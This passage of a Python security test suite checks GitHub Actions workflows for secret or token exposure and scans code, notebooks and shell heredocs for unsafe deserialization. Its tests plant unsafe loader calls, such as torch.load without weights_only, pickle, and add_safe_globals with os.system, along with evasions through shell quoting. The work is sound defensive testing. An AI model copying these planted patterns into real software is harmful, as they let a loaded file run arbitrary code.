        if quote is None and not flow:  # a block-context line starts a node, unless it goes on with a plain scalar
            first = line.lstrip()[:2]
            if deeper is not None and indent > deeper and first and (
                    first[0] in "\"'[{&!" or first[0] in "-?:" and first[1:] in SPACE):
                unreadable.append((row, "a quote, bracket or indicator inside a plain scalar"))
            node, plain = True, False
        inside, closed, kept, i = quote is not None, None, "", 0
        while i < len(line):
            ch, after = line[i], line[i + 1:i + 2]
            if quote:
                if quote == '"' and ch == "\\":  # YAML decodes it before GitHub reads the name
                    unreadable.append((row, "an escape in a double-quoted string"))
                    kept, i = kept + line[i:i + 2], i + 2
                    continue
                if ch == quote and quote == "'" and after == "'":
                    kept, i = kept + ("'" if decoded else "''"), i + 2
                    continue
                if ch == quote:
                    quote, node = None, False
                    closed = len(kept) + 1 if closed is None else closed
            elif ch == "#" and (i == 0 or line[i - 1] in " \t"):
                break
            elif ch == ":" and after in ("'", '"'):
                unreadable.append((row, "a quote right after a colon"))
            elif ch in " \t":
                pass
            elif node:
                if ch == "?" and after in SPACE:  # a key the uses and permissions rules cannot see
                    unreadable.append((row, "an explicit key"))
                elif re.match(r"(?:\*[^\s,\[\]{}]+|<<)[ \t]*:(?:[ \t]|$)", line[i:]):
                    unreadable.append((row, "an alias or a merge key as a key"))
                if ch in "&!":  # an anchor or a tag: the node it names starts after it
                    end = re.match(r"[^\s,\[\]{}]*" if flow else r"\S*", line[i:]).end()
                    if ch == "!" and line[i:i + end] != "!!str":
                        unreadable.append((row, "a tag other than !!str"))
                    kept, i = kept + line[i:i + end], i + end
                    continue
                if ch in "\"'":
                    quote = ch
                elif ch in "[{":
                    flow += 1
                elif ch in "]}" and flow:
                    flow, node = flow - 1, False
                elif ch in "|>" and not flow:
                    node = False
                elif not (ch in "-?:" and after in SPACE or ch == "," and flow):
                    node, plain = False, True
            elif ch == ":" and (after in SPACE or not plain or flow and after in ",[]{}") or ch == "," and flow:
                node, plain = True, False
            elif ch in "]}" and flow:
                flow, plain = flow - 1, False
            kept, i = kept + ch, i + 1
        kept = kept.rstrip()
        kept_lines.append(kept)
        structure.append(kept if not inside else "" if closed is None else " " * closed + kept[closed:])
        if quote is None and BLOCK_SCALAR.search(kept):
            lead = re.match(r"(\s*)((?:-\s+)*)", kept)
            block = (len(lead.group(1)) if re.fullmatch(rf"\s*(?:-\s+)*{PROPERTIES}[|>][1-9+-]{{0,2}}", kept)
                     else len(lead.group(0)))
        if kept.strip():
            deeper = indent if plain and quote is None and not flow else None
    return "\n".join(kept_lines), "\n".join(structure), unreadable


def unquote(value):
    return value[1:-1] if len(value) > 1 and value[0] == value[-1] and value[0] in "'\"" else value


def flow_values(text, key=None):
    """The values of the one-line flow mapping that text starts with ({a: b, c: d}), or of its key entries;
    None if the mapping does not close on the line, or holds a quote (which can hold a , or a })."""
    close = text.find("}")
    if not text.startswith("{") or close < 0 or any(q in text[:close] for q in "'\""):
        return None
    items = [item.partition(":") for item in text[1:close].split(",") if item.strip()]
    return [unquote(v.strip()) for k, _, v in items if key is None or unquote(k.strip()) == key]


def permission_values(body):
    """The value of each permissions key: its scalar, or each value of its flow or block mapping. A block mapping
    is the lines indented deeper than the key, one value each; an empty one, or a flow mapping that does not
    close on its line, gives an empty value, which is not read-only."""
    lines = body.split("\n")
    for m in PERMISSIONS.finditer(body):
        row = body.count("\n", 0, m.start())
        column = m.start() - body.rfind("\n", 0, m.start()) - 1
        rest = body[m.end():].split("\n", 1)[0].strip()
        if rest.startswith("{"):
            values = flow_values(rest)
            yield from [""] if values is None else values
        elif rest:
            yield unquote(rest)
        else:
            children = []
            for line in lines[row + 1:]:
                if line.strip() and len(line) - len(line.lstrip()) <= column:
                    break
                if line.strip():
                    children.append(unquote(line.partition(":")[2].strip() if ":" in line else line.strip()))
            yield from children or [""]


def checkout_credentials(body, at):
    """Every persist-credentials value set in the with of the checkout step whose uses key starts at offset at,
    and "" for a with that sets none. None if the step's shape cannot be read.
    A flow step is the {...} around the key on its line, and is not read if it holds a quote; a block step runs
    from its - line down to the next line indented less than its keys, and only its own with key (at the step's key
    column) is read."""
    lines = body.split("\n")
    row = body.count("\n", 0, at)
    column = at - body.rfind("\n", 0, at) - 1
    line = lines[row]
    if line[:column].count("{") > line[:column].count("}"):
        depth, start = 0, None
        for j in range(column - 1, -1, -1):
            depth += {"}": 1, "{": -1}.get(line[j], 0)
            if depth < 0:
                start = j
                break
        depth, step = 0, None
        for j in range(start, len(line)):
            depth += {"{": 1, "}": -1}.get(line[j], 0)
            if depth == 0:
                step = line[start:j + 1]
                break
        if step is None or any(q in step for q in "'\""):  # a quote can hold a with, a , or a }
            return None
        found = []
        for w in re.finditer(r"""(?<=[{,\s])(["']?)with\1\s*:\s*""", step):
            if step[:w.start()].count("{") - step[:w.start()].count("}") == 1:
                values = flow_values(step[w.end():], "persist-credentials")
                if values is None:
                    return None
                found.extend(values or [""])
        return found
    dash = re.match(r"\s*-\s+$", line[:column])
    if not dash and line[:column].strip():
        return None
    start = row
    while not dash:
        start -= 1
        if start < 0:
            return None
        above = lines[start]
        indent = len(above) - len(above.lstrip())
        dash = re.match(r"(\s*-\s+)\S", above)
        if dash and len(dash.group(1)) == column:
            break
        dash = None
        if above.strip() and indent < column:
            return None
    end = start + 1
    while end < len(lines) and not (lines[end].strip() and len(lines[end]) - len(lines[end].lstrip()) < column):
        end += 1
    found = []
    for r in range(start, end):
        if r != start and (len(lines[r]) - len(lines[r].lstrip()) != column or lines[r].lstrip().startswith("-")):
            continue
        w = re.match(r"""(["']?)with\1\s*:(.*)$""", lines[r][column:])
        if not w:
            continue
        value = w.group(2).strip()
        if value:
            values = flow_values(value, "persist-credentials")
            if values is None:
                return None
        else:
            child, values = None, []
            for below in lines[r + 1:end]:
                if not below.strip():
                    continue
                indent = len(below) - len(below.lstrip())
                if indent <= column:
                    break
                child = indent if child is None else child
                p = re.match(r"""(["']?)persist-credentials\1\s*:(.*)$""", below[indent:])
                if indent == child and p:
                    values.append(unquote(p.group(2).strip()))
        found.extend(values or [""])
    return found


def with_keys(body):
    """The keys of each with mapping: a one-line flow mapping's, or a block mapping's lines one level deeper."""
    lines = body.split("\n")
    for m in re.finditer(r"""(?<![\w-])(["']?)with\1[ \t]*:""", body):
        row, column = body.count("\n", 0, m.start()), m.start() - body.rfind("\n", 0, m.start()) - 1
        rest, keys, child = body[m.end():].split("\n", 1)[0].strip(), [], None
        for item in rest[1:rest.find("}")].split(",") if rest.startswith("{") else []:
            keys.append(unquote(item.partition(":")[0].strip()))
        for line in [] if rest else lines[row + 1:]:
            indent = len(line) - len(line.lstrip())
            if line.strip() and indent <= column:
                break
            child = indent if child is None and line.strip() else child
            if line.strip() and indent == child:
                keys.append(unquote(line.strip().partition(":")[0].strip()))
        yield keys


def uses_values(body, key=USES):
    """(offset of the uses key, its value) for each uses key (or each key the regex key finds): the rest of its line,
    cut at a flow mapping's , or } or a flow sequence's ], with its quotes removed."""
    for m in key.finditer(body):
        start = body.rfind("\n", 0, m.start()) + 1
        before, rest = body[start:m.start()], body[m.end():].split("\n", 1)[0]
        if before.count("{") + before.count("[") > before.count("}") + before.count("]"):
            rest = re.split(r"[,}\]]", rest, maxsplit=1)[0]
        yield m.start(), unquote(rest.strip())


def workflow_problems(name, text, action=False):
    """A workflow that could hand a pull request's code a secret or a write token. Line-based, with no YAML
    parser (CI installs none), on yaml_without_comments: every permissions value must be read, none or read-all;
    every uses value must be a one-line action reference; and every checkout step must set
    persist-credentials: false in its own with. Some shapes these rules cannot read count as a problem. An action
    (action=True) is read with the same rules, but has no top-level permissions of its own."""
    body, structure, unreadable = yaml_without_comments(text)
    problems = []
    if re.search(r"\b(?:pull_request_target|workflow_run)\b", body):
        problems.append(f"{name}: a pull_request_target or workflow_run trigger runs with the base repository's secrets")
    # A secret, to the }} that ends its expression: secrets in any case (secret names are case-insensitive, E-20), or
    # github.token, the GITHUB_TOKEN secret under another name (E-03), or the github context read whole, other than
    # by a property or an index (toJSON(github), github.*), which "includes sensitive information such as
    # github.token" in a job's steps (the external facts of the break test of 6a9df8e, E-03; break test of 6a9df8e,
    # H3); read with each '' in a single-quoted string as the one ' YAML decodes it to.
    if re.search(r"\$\{\{(?:'[^']*'|[^'}]|\}(?!\}))*?\b(?:secrets\b|github\s*(?:\.\s*token\b|\[\s*'token'\s*\])"
                 r"|(?<![.\w-])github\b(?!\s*(?:\.\s*[\w-]|\[)))"
                 r"|\bsecrets:\s*inherit\b", yaml_without_comments(text, decoded=True)[0], re.I):
        problems.append(f"{name}: uses a secret")
    if not action and not re.search(r"^permissions:", structure, re.M):
        problems.append(f"{name}: no top-level permissions, so the token gets the repository's default")
    if re.search(r":\s*write\b|\bwrite-all\b", body) or any(v not in READ_ONLY for v in permission_values(structure)):
        problems.append(f"{name}: asks for a write permission, or for one this check cannot read")
    # GitHub runs shell: python as python {0}, and a template such as python3 {0} as the command it names (the
    # external facts of the break test of 6a9df8e, E-01, E-02), so such a step's run text is not shell text: only
    # bash and sh, as written, are read as shell (the runner ignores case in shell names, E-02; the service's
    # reading is not established). A defaults shell, or one in an action, counts the same (break test of 6a9df8e, H2).
    if any(value not in ("bash", "sh") for _, value in uses_values(structure, SHELL)):
        problems.append(f"{name}: a run step whose shell is not bash or sh, which this check does not read")
    uses = list(uses_values(structure))
    if any(not ACTION.fullmatch(value) for _, value in uses):
        problems.append(f"{name}: a uses value this check cannot read")
    # A reusable workflow in another repository runs as this workflow's jobs, with its token (the external facts of
    # the break test of 6a9df8e, E-06, E-07), and its steps are not here to read (break test of 6a9df8e, H20).
    if any(re.fullmatch(r"[\w.-]+/[\w.-]+/[^\s@]*\.ya?ml@\S+", value, re.I) for _, value in uses):
        problems.append(f"{name}: uses a reusable workflow from another repository, whose steps this check cannot read")
    for at, value in uses:  # owner and repository in any case, and under any path (actions/checkout/.@v4): whether
        # GitHub ignores case, and what it does with such a path, are not established (E-08 of the break test of
        # 6a9df8e reads the runner taking it as the repository actions/checkout)
        checkout = re.match(r"actions/checkout(?:/[^@]*)?@", value, re.I)
        found = checkout_credentials(structure, at) if checkout else ["false"]
        if not found or any(v != "false" for v in found):
            problems.append(f"{name}: a checkout step without persist-credentials: false keeps the token on disk")
            break
    if any(len({k.upper() for k in keys}) < len(set(keys)) for keys in with_keys(structure)):  # INPUT_<UPPER> (E-01)
        problems.append(f"{name}: two inputs of one with differ only in case, so they set one INPUT_ variable")
    return problems + [f"{name}:{row}: YAML this check cannot read ({what})" for row, what in dict.fromkeys(unreadable)]


def ci_problems(root=ROOT):
    """workflow_problems for each workflow in .github/workflows, and for each local action (uses: ./dir) that they
    or those actions run, since its steps run in the workflow's job: dir/action.yml or dir/action.yaml, read with the
    same rules. A local action with neither file is a problem; a reusable workflow (./x.yml) is read as a workflow."""
    workflows = sorted((root / ".github" / "workflows").glob("*.y*ml"))
    queue = [(w.name, w.read_text(encoding="utf-8"), False) for w in workflows]
    problems, seen = [], set()
    while queue:
        name, text, action = queue.pop(0)
        problems += workflow_problems(name, text, action)
        for _, value in uses_values(yaml_without_comments(text)[1]):
            if not value.startswith("./") or value in seen or Path(value).suffix in (".yml", ".yaml"):
                continue
            seen.add(value)
            found = [root / value / n for n in ("action.yml", "action.yaml") if (root / value / n).is_file()]
            if not found:
                problems.append(f"{name}: uses {value}, a local action this check cannot find")
            queue += [(f.relative_to(root).as_posix(), f.read_text(encoding="utf-8"), True) for f in found]
    return problems


def write_notebook(path, *sources):
    path.write_text(json.dumps({"cells": [{"cell_type": "code", "source": [s], "outputs": []} for s in sources]}),
                    encoding="utf-8")
    return path


def planted(*parts):
    """A test string built at run time, so this file holds none of the strings the scan reports."""
    return "".join(parts)


class CheckpointLoadingTests(unittest.TestCase):
    def test_every_torch_load_reads_weights_only(self):
        files = tracked_files()
        self.assertEqual(loading_problems(files), [])
        scanned = {name: src for name, src, _ in python_sources(files)}
        self.assertTrue(all("torch.load" in scanned.get(n, "") for n in ("model/generate.py", "model/train.py")),
                        "the scan read no loader")

    def test_the_fallback_skips_every_folder_a_gitignore_names(self):
        # Break test of 1da422d, H25: knowledge/.gitignore's cache/ was not in IGNORED.
        folders = {line.strip().strip("/") for f in tracked_files() if f.name == ".gitignore"
                   for line in f.read_text(encoding="utf-8").splitlines() if line.strip().endswith("/")}
        self.assertTrue(folders)
        self.assertLessEqual(folders, IGNORED)

    def test_the_check_finds_each_unsafe_form(self):
        bad = {planted('import torch\ntorch.lo', 'ad(p)'): 1, "import torch as t\nt.load(p, weights_only=False)": 1,
               "from torch import load\nload(p, map_location='cpu')": 2,
               planted('import torch\nflag = True\ntorch.lo', 'ad(p, weights_only=flag)'): 1,
               planted('import torch\ntorch.serialization.lo', 'ad(p, **kw)'): 1, planted('import pic', 'kle'): 1,
               planted('from di', 'll import lo', 'ad'): 1,
               "import torch\ntorch.load(p, weights_only=True)": 0, "import json\njson.load(f)": 0}
        for src, n in bad.items():
            self.assertEqual(len(unsafe_loading("planted", src)), n, src)
        self.assertEqual(len(unsafe_loading_in_shell("x.sh", planted("python - <<'PY'\ntorch.lo", 'ad(p)\nPY'))), 1)

    def test_a_notebook_cell_that_loads_through_a_shell_or_a_magic_is_found(self):
        # Codex's review of abfb583: ! and % lines were blanked before the check, so their loads went unread.
        cells = {planted("!python -c 'import torch; torch.lo", 'ad("checkpoint.pt", weights_only=False)\''): 1,
                 planted('%time m = torch.lo', 'ad(p)'): 1,
                 # 2 each: the shell reading's, and that of a cell magic outside RUNS_BODY with a loader call (H17)
                 planted("%%bash\npython -c 'import torch; torch.lo", 'ad("c.pt")\''): 2,
                 planted("%%script bash\n'python3' '-c' 'import torch; torch.lo", "ad(p)'"): 2,
                 planted("!python -c 'import pic", 'kle; print(pic', "kle)'"): 1,
                 planted('import torch\n!echo hi\nx = torch.lo', 'ad(p)'): 1,
                 "!pip install -q modal==1.7.1": 0,
                 "!python -c 'import torch; torch.load(\"c.pt\", weights_only=True)'": 0,
                 "%%time\nimport torch\nx = torch.load(p, weights_only=True)": 0}
        with tempfile.TemporaryDirectory() as tmp:
            notebook = Path(tmp) / "n.ipynb"
            for source, n in cells.items():
                with self.subTest(source):
                    notebook.write_text(json.dumps({"cells": [{"cell_type": "code", "source": [source],
                                                               "outputs": []}]}), encoding="utf-8")
                    self.assertEqual(len(loading_problems([notebook], Path(tmp))), n)

    def test_a_notebook_s_cells_share_one_namespace(self):
        # Codex's review of b7a3577: each cell was read with its own aliases, so an import in one cell and the load
        # in the next passed.
        cases = {("from torch import load", "x = load('checkpoint.pt', weights_only=False)"): 2,
                 ("import torch as t", "x = t.load(p)"): 1,
                 ("import torch as t", "!echo hi", "x = t.load(p, weights_only=True)"): 0}
        with tempfile.TemporaryDirectory() as tmp:
            for cells, n in cases.items():
                with self.subTest(cells):
                    notebook = write_notebook(Path(tmp) / "n.ipynb", *cells)
                    self.assertEqual(len(loading_problems([notebook], Path(tmp))), n)
            notebook = write_notebook(Path(tmp) / "n.ipynb", "import torch as t", "x = t.load(p)")
            self.assertEqual(loading_problems([notebook], Path(tmp)),
                             ["n.ipynb cell 1:1: torch.load without weights_only=True"])

    def test_a_loader_reached_another_way_is_found(self):
        cases = {"from torch import load\nload(p)\nfrom json import load": 2,
                 "import torch\nloader = torch.load\nloader(p)": 1,
                 "import torch, functools\nf = functools.partial(torch.load, weights_only=False)": 1,
                 planted('import a\nx = a.torch.lo', 'ad(p)'): 1,
                 "from torch.serialization import load as read": 1,
                 # torch 2.8.0's torch.serialization.__all__ holds add_safe_globals and safe_globals too
                 "from torch.serialization import *\nload(p)": 4, "from torch import *\nx = 1": 1,
                 "import torch\nx = torch.load(p, weights_only=True)\ny = torch.nn.Linear(2, 2).load_state_dict": 0}
        for src, n in cases.items():
            with self.subTest(src):
                self.assertEqual(len(unsafe_loading("planted", src)), n)
        with tempfile.TemporaryDirectory() as tmp, self.subTest("re-exported by another module"):
            (Path(tmp) / "a.py").write_text("from torch import load as tl\n", encoding="utf-8")
            (Path(tmp) / "b.py").write_text("from a import tl\nx = tl(p)\n", encoding="utf-8")
            self.assertEqual(len(loading_problems([Path(tmp) / "a.py", Path(tmp) / "b.py"], Path(tmp))), 1)

    def test_a_module_alias_imported_from_another_tracked_module_is_followed(self):
        # Break test of 6a9df8e, H4: the alias table was built per file, so from util import np, t, or util.t, in
        # another module was not read as numpy and torch, and these four loads (seen run with stand-ins) passed.
        files = {"util.py": "import numpy as np\nimport torch as t\n",
                 "b.py": "from util import np, t\nx = np.load(p, allow_pickle=True)\ny = t.load(p)\n",
                 "c.py": "import util\nx = util.np.load(p, allow_pickle=True)\ny = util.t.load(p)\n",
                 "d.py": "from util import t\ny = t.load(p, weights_only=True)\n"}
        with tempfile.TemporaryDirectory() as tmp:
            for file, src in files.items():
                (Path(tmp) / file).write_text(src, encoding="utf-8")
            self.assertEqual(loading_problems([Path(tmp) / file for file in files], Path(tmp)),
                             ["b.py:2: numpy.load without allow_pickle=False", "b.py:3: torch.load without weights_only=True",
                              "c.py:2: numpy.load without allow_pickle=False", "c.py:3: torch.load without weights_only=True"])

    def test_a_name_bound_to_two_loaders_is_read_as_each_whatever_the_hash_seed(self):
        # Codex's review of 62ded94 (5079937536): the first loader found in a set was the only one read, so whether
        # t.load passed as torch.load or failed as torch.hub.load (or numpy.load) depended on PYTHONHASHSEED, and so
        # did which loader getattr named. Python reads the seed at start, so each seed runs in a process of its own.
        cases = {"import torch as t\nimport torch.hub as t\nt.load('local_repo', 'model', source='local', weights_only=True)":
                 ["planted:3: torch.hub.load, which can run code from the file it loads"],
                 "import torch as t\nimport numpy as t\nt.load(p, allow_pickle=False)":
                 ["planted:3: torch.load without weights_only=True"],
                 "import torch as t\nimport torch.hub as t\ngetattr(t, 'load')(p)":
                 ["planted:3: torch.load used other than in a call, so weights_only goes unread",
                  "planted:3: torch.hub.load, which can run code from the file it loads",
                  "planted:3: torch used as a value, so a load through it goes unread"]}
        code = ("import json, sys\nsys.path.insert(0, sys.argv[1])\nimport test_security\n"
                "print(json.dumps(test_security.unsafe_loading('planted', sys.argv[2])))")
        for src, expected in cases.items():
            for seed in range(8):
                with self.subTest(src, seed=seed):
                    out = subprocess.run([sys.executable, "-c", code, str(HERE), src], capture_output=True, text=True,
                                         check=True, env={**os.environ, "PYTHONHASHSEED": str(seed)}).stdout
                    self.assertEqual(json.loads(out), expected)

    def test_every_other_loader_that_can_run_code_is_found(self):
        # Break test of 1da422d, H13: torch.hub.load_state_dict_from_url (weights_only off by default),
        # numpy.load(allow_pickle=True) and pandas.read_pickle ran a file's payload with torch 2.8.0, numpy 2 and
        # pandas 3; the other names below load code or pickles too. None was looked for.
        bad = {"import torch\ntorch.hub.load_state_dict_from_url(u)": 1, "import torch\ntorch.hub.load('a/b', 'm')": 1,
               "import torch\ntorch.utils.model_zoo.load_url(u, weights_only=False)": 1, "import torch\ntorch.jit.load(p)": 1,
               "import numpy as np\nnp.load(p, allow_pickle=True)": 1, "import numpy\nnumpy.load(p, **kw)": 1,
               "import pandas as pd\npd.read_pickle(p)": 1, "from pandas import read_pickle\nread_pickle(p)": 2,
               "import torch\ntorch.package.PackageImporter(p).load_pickle('a', 'b')": 1,
               "import multiprocessing.reduction\nmultiprocessing.reduction.ForkingPickler.loads(b)": 1,
               "import torch\ntorch.serialization._load(p)": 1, "from torch.hub import *": 2,
               "import torch\ntorch.hub.load_state_dict_from_url(u, weights_only=True)": 0,
               "import numpy as np\nnp.load(p)\nnp.load(p, allow_pickle=False)": 0}
        for src, n in bad.items():
            with self.subTest(src):
                self.assertEqual(len(unsafe_loading("planted", src)), n)
        self.assertEqual(unsafe_loading("planted", "import pandas as pd\npd.read_pickle(p)"),
                         ["planted:2: pandas.read_pickle, which can run code from the file it loads"])

    def test_a_loader_reached_through_a_module_namespace_or_a_resolver_is_found(self):
        # Break test of 6a9df8e, H11: a module that is the base of a lookup is not a value, so a lookup that does not
        # end in a loader's name went unread. With torch 2.8.0, torch.serialization.pickle is pickle and the other
        # three are torch.load (seen).
        cases = {"import torch\nm = torch.serialization.pickle.load(open(p, 'rb'))":
                 "torch.serialization.pickle, a pickle-family module, which can run code from the file it loads",
                 "import torch\nm = torch.__dict__['load'](p)":
                 "torch.__dict__ looks a name up in torch, so a load through it goes unread",
                 "import torch as t\nm = t.__getattribute__('load')(p)":
                 "torch.__getattribute__ looks a name up in torch, so a load through it goes unread",
                 "import pkgutil\nm = pkgutil.resolve_name('torch:load')(p)":
                 "imports torch:load dynamically, so a load through it goes unread"}
        for src, problem in cases.items():
            with self.subTest(src):
                self.assertEqual(unsafe_loading("planted", src), [f"planted:2: {problem}"])
        for src in ("import torch\nname = torch.__name__\nf = torch.nn.functional.relu",
                    "import pkgutil\nf = pkgutil.resolve_name('os.path:join')"):
            with self.subTest(src):
                self.assertEqual(unsafe_loading("planted", src), [])

    def test_numpy_read_array_and_torch_distributed_checkpoint_loads_are_found(self):
        # Break test of 6a9df8e, H23: numpy 2.5.3's np.lib.format.read_array with allow_pickle=True and torch 2.8.0's
        # torch.distributed.checkpoint.load each ran a file's payload (seen), and neither was looked for.
        bad = {"import numpy as np\nnp.lib.format.read_array(f, allow_pickle=True)": 1,
               "import numpy as np\nnp.lib.format.read_array(f, True)": 1,
               "from numpy.lib.format import read_array\nread_array(f)": 1,
               "import torch.distributed.checkpoint as dcp\ndcp.load(sd, checkpoint_id=p)": 1,
               "import torch\ntorch.distributed.checkpoint.load_state_dict(sd, r)": 1,
               "import numpy as np\nnp.lib.format.read_array(f)\nnp.lib.format.read_array(f, allow_pickle=False)": 0,
               "import torch\nm = torch.nn.Linear(2, 2)\nm.load_state_dict(s)": 0}
        for src, n in bad.items():
            with self.subTest(src):
                self.assertEqual(len(unsafe_loading("planted", src)), n)
        self.assertEqual(unsafe_loading("planted", "import torch.distributed.checkpoint as dcp\ndcp.load(sd)"),
                         ["planted:2: torch.distributed.checkpoint.load, which can run code from the file it loads"])

    def test_each_listed_pickle_module_dynamic_import_and_getattr_is_found(self):
        # Break test of 6a9df8e, H12: these members were named by no planted case, so a test_security.py with any one
        # of them removed passed every test (ce_h12_mutation_later.py --run, 14 of 14).
        for module in ("_pickle", "cPickle", "cloudpickle", "joblib", "shelve"):
            with self.subTest(module):
                self.assertEqual(unsafe_loading("planted", planted("import ", module)),
                                 [f"planted:1: imports {module}, which can run code from the file it loads"])
        for module, call in (("builtins", "__import__"), ("importlib", "__import__"), ("sys", "modules.get")):
            with self.subTest(call):
                self.assertEqual(unsafe_loading("planted", f"import {module}\nm = {module}.{call}('torch')"),
                                 ["planted:2: imports torch dynamically, so a load through it goes unread"])
        self.assertEqual(unsafe_loading("planted", "import builtins, torch\nf = builtins.getattr(torch, 'load')"),
                         ["planted:2: torch.load used other than in a call, so weights_only goes unread",
                          "planted:2: torch used as a value, so a load through it goes unread"])

    def test_a_widened_weights_only_allowlist_is_found(self):
        # Break test of 1da422d, H14: after add_safe_globals or inside safe_globals, torch 2.8.0's weights_only=True
        # load called the allowlisted global from the file.
        cases = {"import torch, os\ntorch.serialization.add_safe_globals([os.system])\n"
                 "torch.load(p, weights_only=True)": 1,
                 "import torch, builtins\nwith torch.serialization.safe_globals([builtins.eval]):\n"
                 "    torch.load(p, weights_only=True)": 1,
                 "from torch.serialization import add_safe_globals as allow\nallow([print])": 2}
        for src, n in cases.items():
            with self.subTest(src):
                self.assertEqual(len(unsafe_loading("planted", src)), n)
        self.assertEqual(unsafe_loading("planted", "import torch\ntorch.serialization.add_safe_globals([f])"),
                         ["planted:2: torch.serialization.add_safe_globals, which lets weights_only=True build more "
                          "than tensors and plain data"])

    def test_code_in_a_python_string_is_read_as_shell_text(self):
        # Break test of 1da422d, H11: subprocess, os.system, exec and a notebook's get_ipython().system run a string as
        # code, and neither the Python nor the shell reading looked inside one. Built at run time, as the scan now
        # reads this file's strings too.
        code = planted("import torch; torch.lo", "ad(p)")
        cases = {"m.py": f"import subprocess, sys\nsubprocess.run([sys.executable, '-c', {code!r}])\n",
                 "o.py": f"import os\nos.system(\"python3 -c '{code}'\")\n", "e.py": f"x = 1\nexec({code!r})\n"}
        with tempfile.TemporaryDirectory() as tmp:
            for file, src in cases.items():
                with self.subTest(file):
                    (Path(tmp) / file).write_text(src, encoding="utf-8")
                    self.assertEqual(loading_problems([Path(tmp) / file], Path(tmp)),
                                     [f"{file}:2: torch.load without weights_only=True"])
            notebook = write_notebook(Path(tmp) / "n.ipynb", "x = 1", f"get_ipython().system(\"python -c '{code}'\")")
            self.assertEqual(loading_problems([notebook], Path(tmp)),
                             ["n.ipynb cell 1:1: torch.load without weights_only=True"])

    def test_a_heredoc_is_read_as_bash_reads_it(self):
        # Break test of 1da422d, H15: bash 5.2.21 hands python t.load(p) from each of these (seen with cat), and none
        # gave a problem: another delimiter, a quoted part, a terminator line that is not exactly the delimiter, a
        # \-newline that bash joins, and a << that is not a heredoc before the real one.
        load = planted("import torch as t\nt.lo", "ad(p)\n")
        cases = {"python - <<'PY-END'\n" + load + "PY-END\n": 3, "python - <<\\PY\n" + load + "PY\n": 3,
                 "python - <<P'Y'\n" + load + "PY\n": 3, "python - << 'P Y'\n" + load + "P Y\n": 3,
                 "python - <<'PY'\nimport torch as t\ns = '''\n  PY\n'''\n" + planted("t.lo", "ad(p)\n") + "PY\n": 6,
                 "python - <<'PY'\nimport torch as t\nPY \n" + planted("t.lo", "ad(p)\n") + "PY\n": 4,
                 "python - <<PY\nimport torch\n" + planted("torch.lo\\\n", "ad(p)\n") + "PY\n": 3,
                 "bash <<SH\n" + planted("python3 -c 'import torch; torch.lo\\\n", "ad(p)'\n") + "SH\n": 2,
                 "echo $((1<<PY))\npython - <<'PY'\n" + load + "PY\n": 4}
        for text, row in cases.items():
            with self.subTest(text):
                self.assertEqual(unsafe_loading_in_shell("x.sh", text),
                                 [f"x.sh:{row}: torch.load without weights_only=True"])
        self.assertEqual(unsafe_loading_in_shell("x.sh", planted("python3 - <", "<PY\nimport torch\n$X(p)\nPY\n")),
                         ["x.sh:1: a Python heredoc this check cannot read"])

    def test_a_name_the_shell_splits_or_expands_is_a_problem(self):
        # Break test of 1da422d, H16: bash joins each of these into python3 -c 'import torch; torch.load(p)' (or
        # import pickle), and the search by name found none.
        cases = {planted("python3 -c 'import torch; torch.lo", "''ad(p)'"): "torch.load",
                 planted('python3 -c "import torch; torch.l', '"oad"(p)"'): "torch.load",
                 planted('L=load; python3 -c "import torch; torch.', '$L(p)"'): "torch.load",
                 planted("python3 -c import\\ torch\\;\\ torch.lo", "\\ad\\(p\\)"): "torch.load",
                 planted("python3 -c 'import pic", "''kle'"): "imports pickle"}
        for text, what in cases.items():
            with self.subTest(text):
                self.assertEqual(unsafe_loading_in_shell("x.sh", text),
                                 [f"x.sh:1: {what} split by shell quoting or expansion, which this check cannot read"])
        safe = "python3 -c \"import torch; torch.load('c', weights_only=True)\""
        self.assertEqual(unsafe_loading_in_shell("x.sh", safe), [])

    def test_a_name_split_by_a_line_continuation_is_a_problem_on_the_line_it_starts(self):
        # Codex's review of 62ded94 (5079937546): bash 5.2.21 removes a \-newline outside single quotes, so it hands
        # python3 import torch; torch.load(p) from the first three (seen with printf), and the check found none. The
        # fourth is split by quoting alone after a continuation: its row must stay the one the name is on.
        cases = {planted("python3 -c 'import torch; torch.lo'\\\n'", "ad(p)'"): 1,
                 planted("echo hi\npython3 -c 'import torch; torch.lo'\\\n'", "ad(p)'\necho done"): 2,
                 planted('L=load; python3 -c "import torch; torch.\\\n', '$L(p)"'): 1,
                 planted("python3 -c \\\n  'import torch; torch.lo''", "ad(p)'"): 2}
        for text, row in cases.items():
            with self.subTest(text):
                self.assertEqual(unsafe_loading_in_shell("x.sh", text),
                                 [f"x.sh:{row}: torch.load split by shell quoting or expansion, which this check "
                                  "cannot read"])
        safe = "python3 -c \\\n  \"import torch; torch.load('c', weights_only=True)\"\necho \\\n  done"
        self.assertEqual(unsafe_loading_in_shell("x.sh", safe), [])

    def test_a_whole_name_the_shell_merges_into_a_longer_word_cancels_no_split_name(self):
        # Break test of 6a9df8e, H10: names were matched by row, so my'"torch.load(..., weights_only=True), which the
        # shell hands python3 as mytorch.load, cancelled the split torch.lo"'ad(q) on its row. bash 5.2.21 hands
        # python3 'mytorch.load(p, weights_only=True); torch.load(q)' (seen).
        split = ["x.sh:1: torch.load split by shell quoting or expansion, which this check cannot read"]
        text = planted("python3 -c 'import torch as mytorch; import torch; my'\"", "torch.lo", "ad(p, weights_only=True); ",
                       "torch.lo", "\"'ad(q)'")
        self.assertEqual(unsafe_loading_in_shell("x.sh", text), split)
        text = planted("python3 -c 'import torch; '\"", "torch.lo", "ad(p, weights_only=True); torch.lo",
                       "\"'ad(q, weights_only=True)'")
        self.assertEqual(unsafe_loading_in_shell("x.sh", text), split)  # split, though it is safe: fail closed
        text = planted("python3 -c \"import torch; torch.lo", "ad(p, weights_only=True)\"")
        self.assertEqual(unsafe_loading_in_shell("x.sh", text), [])

    def test_an_expansion_in_or_before_a_name_is_a_problem(self):
        # Break test of 6a9df8e, H7: only an expansion after torch. was looked for, so these passed, though bash
        # 5.2.21 hands python3 torch.load(p) or import pickle for each (seen; X unset, T=torch).
        load = "x.sh:{}: torch.load split by shell quoting or expansion, which this check cannot read"
        cases = {planted('python3 -c "import torch; tor${X}ch.lo', 'ad(p)"'): [load.format(1)],
                 planted('python3 -c "import torch; torch${X}.lo', 'ad(p)"'): [load.format(1)],
                 planted('python3 -c "import torch; tor`true`ch.lo', 'ad(p)"'): [load.format(1)],
                 planted('T=torch\npython3 -c "import torch; ${T}.lo', 'ad(p)"'): [load.format(2)],
                 planted('python3 -c "import torch; $(echo torch).lo', 'ad(p)"'): [load.format(1)],
